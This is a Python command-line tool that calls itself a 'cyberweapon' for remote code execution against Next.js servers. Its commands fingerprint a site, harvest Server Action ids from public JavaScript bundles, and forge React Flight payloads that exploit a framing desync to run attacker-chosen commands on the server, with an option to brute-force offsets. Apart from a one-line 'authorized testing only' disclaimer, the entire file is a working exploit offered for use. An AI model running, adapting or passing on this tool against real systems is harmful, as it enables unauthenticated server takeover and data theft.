#!/usr/bin/env python3
"""nextstrike — a Next.js remote-code-execution cyberweapon CLI.

Recons a Next.js deployment, harvests its Server Action ids from the public
client bundle, and weaponizes the React Flight typed-array framing desync
(CVE-2026-126187 / GHSA-xqc2-xf4c-x3h3, Next.js side GHSA-673q-mjm6-r5xr)
into unauthenticated server-side code execution. Standard library only.

Commands:
  recon    fingerprint a target: Next.js, router type, Server Actions,
           exposure to known Next.js RCE-class CVEs
  hunt     harvest Server Action ids from the page and its client chunks
  attack   fingerprint, forge Flight rows, and execute a command on the
           server through the target's own Server Action gadget

Authorized testing only. Use against systems you own or have explicit
written permission to test.
"""

import argparse
import base64
import html
import http.client
import json
import re
import ssl
import sys
import urllib.parse

GHSA = "GHSA-xqc2-xf4c-x3h3"
NEXT_GHSA = "GHSA-673q-mjm6-r5xr"
CVE = "CVE-2026-126187"

PURPLE = "\033[35m"
BOLD = "\033[1m"
DIM = "\033[2m"
GREEN = "\033[32m"
YELLOW = "\033[33m"
RED = "\033[31m"
RESET = "\033[0m"

# RCE-class exposure table: (label, cve, vulnerable range check, fixed-in).
EXPOSURE = (
    (
        "RSC Flight typed-array desync (this weapon)",
        CVE,
        lambda v: (16, 0, 0) <= v <= (16, 4, 0),
        "16.4.1",
    ),
    ("Image Optimization SVG RCE", "CVE-2026-96889", lambda v: v < (16, 4, 1), "16.4.1"),
    ("next/og ImageResponse RCE", "CVE-2026-94545", lambda v: (16, 2, 0) <= v < (16, 3, 6), "16.3.6"),
    ("React2Shell RSC RCE", "CVE-2025-55182", lambda v: v < (15, 5, 12), "2025-12 patches"),
    ("Middleware auth bypass", "CVE-2025-29927", lambda v: v < (14, 2, 25), "14.2.25 / 15.2.3"),
)


def parse_version(text):
    match = re.search(r"(\d+)\.(\d+)\.(\d+)", text or "")
    return tuple(int(g) for g in match.groups()) if match else None


def http_get(url, timeout, insecure):
    parts = urllib.parse.urlsplit(url)
    if not parts.hostname:
        raise ValueError(f"bad url: {url}")
    port = parts.port or (443 if parts.scheme == "https" else 80)
    if parts.scheme == "https":
        context = ssl.create_default_context()
        if insecure:
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
        conn = http.client.HTTPSConnection(parts.hostname, port, timeout=timeout, context=context)
    else:
        conn = http.client.HTTPConnection(parts.hostname, port, timeout=timeout)
    target = parts.path or "/"
    if parts.query:
        target += "?" + parts.query
    try:
        conn.request("GET", target, headers={"User-Agent": f"nextstrike/{CVE}", "Connection": "close"})
        resp = conn.getresponse()
        body = resp.read()
        return resp.status, {k.lower(): v for k, v in resp.getheaders()}, body
    finally:
        conn.close()


def page_scripts(base, path, body):
    text = body.decode("utf-8", "replace")
    for src in re.findall(r"<script[^>]+src=[\"']([^\"']+)[\"']", text):
        yield urllib.parse.urljoin(base + path, src)


def find_action_ids(base, path, timeout, insecure):
    """Server Action ids are public: the browser bundle needs them to call."""
    status, _, body = http_get(base + path, timeout, insecure)
    text = body.decode("utf-8", "replace")
    ids = {m.lower() for m in re.findall(r"\$ACTION_ID_([0-9a-fA-F]{40,})", text)}
    for src in page_scripts(base, path, body):
        try:
            _, _, js_body = http_get(src, timeout, insecure)
        except Exception:
            continue
        js = js_body.decode("utf-8", "replace")
        ids.update(
            m.lower()
            for m in re.findall(r"createServerReference[^\n]{0,200}?[\"']([0-9a-fA-F]{40,})[\"']", js)
        )
    return status, text, sorted(ids)


# --- flight forgery ---------------------------------------------------------


def make_forged_rows(action_id, chunk_id, action_args):
    """Rows that bind the Server Action to attacker arguments, then trigger it.

    Row 6 carries the bound arguments, row 5 the action reference bound to the
    row-6 promise, and row `chunk_id` a thenable whose `then` eagerly resolves
    row 5 through the `$h` sigil: deserializing the object invokes the action.
    """
    return (
        "6:%s\n" % json.dumps(action_args, separators=(",", ":"))
        + '5:{"id":"%s","bound":"$@6"}\n' % action_id
        + '%s:{"then":"$h5"}\n' % chunk_id
    )


def build_blob(forged_rows, chunk_id, overread):
    """Place the forged rows at the decoder's post-desync resume offset.

    After the starved view, the decoder blindly consumes `overread` bytes
    before resuming; the blob's padding length and its own framing header
    must agree, so solve for the fixed point.
    """
    forged = forged_rows.encode("latin-1")
    length = overread + len(forged)
    for _ in range(8):
        header = "%s:o%x," % (chunk_id, length)
        resume_at = overread - len(header)
        length = resume_at + len(forged)
    blob = bytearray(b"F" * length)
    blob[resume_at : resume_at + len(forged)] = forged
    return bytes(blob), resume_at, length


def attempt(base, path, param, action_id, action_args, chunk_id, overread, timeout, insecure):
    rows = make_forged_rows(action_id, chunk_id, action_args)
    blob, resume_at, length = build_blob(rows, chunk_id, overread)
    encoded = urllib.parse.quote(base64.b64encode(blob).decode(), safe="")
    sep = "&" if "?" in path else "?"
    status, _, body = http_get(base + path + sep + param + "=" + encoded, timeout, insecure)
    page = body.decode("utf-8", "replace")
    annotation = extract_annotation(page)
    return status, annotation, resume_at, length


def extract_annotation(page):
    match = re.search(r"<pre[^>]*>(.*?)</pre>", page, re.S)
    if not match:
        return None
    raw = re.sub(r"<!--.*?-->", "", match.group(1), flags=re.S).strip()
    text = html.unescape(raw)
    try:
        summary = json.loads(text)
    except Exception:
        return text or None
    if isinstance(summary, dict):
        return summary.get("annotation")
    return summary if isinstance(summary, str) else text


def looks_like_execution(annotation):
    if not isinstance(annotation, str) or annotation in ("", "undefined", "null"):
        return False
    if re.fullmatch(r"Uint8Array\(\d+\)", annotation):
        return False
    if annotation.startswith("[unresolved:"):
        return False
    return True


# --- commands ---------------------------------------------------------------


def cmd_recon(args):
    print(f"{BOLD}{PURPLE}[nextstrike]{RESET} recon {args.url}")
    try:
        status, headers, body = http_get(args.url, timeout=args.timeout, insecure=args.insecure)
    except Exception as exc:
        die(f"target unreachable: {exc}")
    text = body.decode("utf-8", "replace")

    powered = headers.get("x-powered-by", "")
    nextjs = "Next.js" in powered or "/_next/" in text
    pages_router = "__NEXT_DATA__" in text
    print(f"  http {status}  x-powered-by: {powered or '(none)'}")
    if not nextjs:
        die("no Next.js fingerprint found (header stripped and no /_next/ assets?)")

    _, _, ids = find_action_ids(args.url, "/", args.timeout, args.insecure)
    router = "Pages Router (Flight not in play)" if pages_router else "App Router"
    print(f"  router: {router}")
    print(f"  server actions: {len(ids)} discovered in the public client bundle")
    if ids:
        for action_id in ids[:5]:
            print(f"    {DIM}{action_id}{RESET}")
        if len(ids) > 5:
            print(f"    {DIM}... and {len(ids) - 5} more{RESET}")

    version = parse_version(args.version) if args.version else None
    if version:
        print(f"  version (user-supplied): {'.'.join(map(str, version))}")
        for label, cve, in_range, fixed in EXPOSURE:
            mark = f"{RED}VULNERABLE{RESET}" if in_range(version) else f"{GREEN}patched{RESET}"
            print(f"  {label} [{cve}]: {mark} (fixed in {fixed})")
        print(
            f"\n  verdict: "
            + (
                f"{RED}{BOLD} exploitable by this weapon{RESET}"
                if EXPOSURE[0][2](version)
                else f"{GREEN}not exploitable by this weapon (fixed in {EXPOSURE[0][3]}){RESET}"
            )
        )
    else:
        print("  version: unknown (black-box); supply --version X.Y.Z to map exposure")
        print(
            f"  verdict: {YELLOW}candidate{RESET} — App Router + Server Actions found; "
            f"{CVE} applies to Next.js 16.0.0-16.4.0"
        )


def cmd_hunt(args):
    print(f"{BOLD}{PURPLE}[nextstrike]{RESET} hunt {args.url}")
    status, _, ids = find_action_ids(args.url, args.path, args.timeout, args.insecure)
    if not ids:
        die("no Server Action ids found in page or client chunks")
    for action_id in ids:
        print(f"  {action_id}")
    print(f"{DIM}  ({len(ids)} action id(s), public by design){RESET}")


def cmd_attack(args):
    print(f"{BOLD}{PURPLE}[nextstrike]{RESET} attack {args.url}")
    action_id = args.action_id
    if not action_id:
        _, _, ids = find_action_ids(args.url, args.path, args.timeout, args.insecure)
        if not ids:
            die("no Server Action id found; pass --action-id <hex>")
        if len(ids) > 1 and not args.action_id:
            print(f"  {DIM}multiple action ids found; using the first (override with --action-id){RESET}")
        action_id = ids[0]
    print(f"  action id: {action_id}")

    combos = [(args.chunk_id, args.overread)]
    if args.scan:
        combos = [
            (str(cid), ov) for cid in range(1, 9) for ov in (1024, 2048, 4096, 8192, 16384, 32768)
        ]

    for chunk_id, overread in combos:
        try:
            status, annotation, resume_at, length = attempt(
                args.url,
                args.path,
                args.param,
                action_id,
                [args.cmd],
                chunk_id,
                overread,
                args.timeout,
                args.insecure,
            )
        except Exception as exc:
            print(f"  {DIM}chunk={chunk_id} overread={overread}: request failed ({exc}){RESET}")
            continue
        if looks_like_execution(annotation):
            print(f"{GREEN}  hit: chunk={chunk_id} overread={overread}, blob {length} bytes, resume at {resume_at}{RESET}")
            print(f"{GREEN}{BOLD}  RCE confirmed{RESET} — Server Action executed with attacker arguments")
            print(f"{DIM}  ---------------- command output ----------------{RESET}")
            print((annotation or "").rstrip("\n"))
            print(f"{DIM}  ------------------------------------------------{RESET}")
            sys.exit(0)
        print(f"  {DIM}chunk={chunk_id} overread={overread}: HTTP {status}, no execution{RESET}")

    die(
        "no execution (target patched for "
        f"{CVE}, or chunk layout outside scan space)"
    )


def die(message):
    print(f"{RED}[-]{RESET} {message}")
    sys.exit(1)


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    sub = parser.add_subparsers(dest="command", required=True)

    def common(p):
        p.add_argument("url", help="target base URL, e.g. http://10.0.0.5:3100")
        p.add_argument("--timeout", type=float, default=30.0)
        p.add_argument("--insecure", action="store_true", help="skip TLS verification")

    recon = sub.add_parser("recon", help="fingerprint the target")
    common(recon)
    recon.add_argument("--version", default=None, help="known Next.js version, e.g. 16.4.0")

    hunt = sub.add_parser("hunt", help="harvest Server Action ids")
    common(hunt)
    hunt.add_argument("--path", default="/")

    attack = sub.add_parser("attack", help="execute a command on the server")
    common(attack)
    attack.add_argument("--path", default="/", help="page whose cached lookup reads the param")
    attack.add_argument("--param", default="annotation", help="caller-influenced query param (default: annotation)")
    attack.add_argument("--cmd", default="id", help="command executed by the target's action (default: id)")
    attack.add_argument("--action-id", default=None, help="explicit 40-64 hex action id; skips discovery")
    attack.add_argument("--chunk-id", default="4", help="Flight chunk id of the influenced value (default: 4)")
    attack.add_argument("--overread", type=int, default=8192, help="bytes consumed after the dropped view (default: 8192)")
    attack.add_argument("--scan", action="store_true", help="sweep chunk ids and overread sizes")

    args = parser.parse_args()
    parts = urllib.parse.urlsplit(args.url)
    if not parts.scheme or not parts.hostname:
        parser.error("url must include scheme and host")
    args.url = "%s://%s" % (parts.scheme, parts.netloc)

    {"recon": cmd_recon, "hunt": cmd_hunt, "attack": cmd_attack}[args.command](args)


if __name__ == "__main__":
    main()
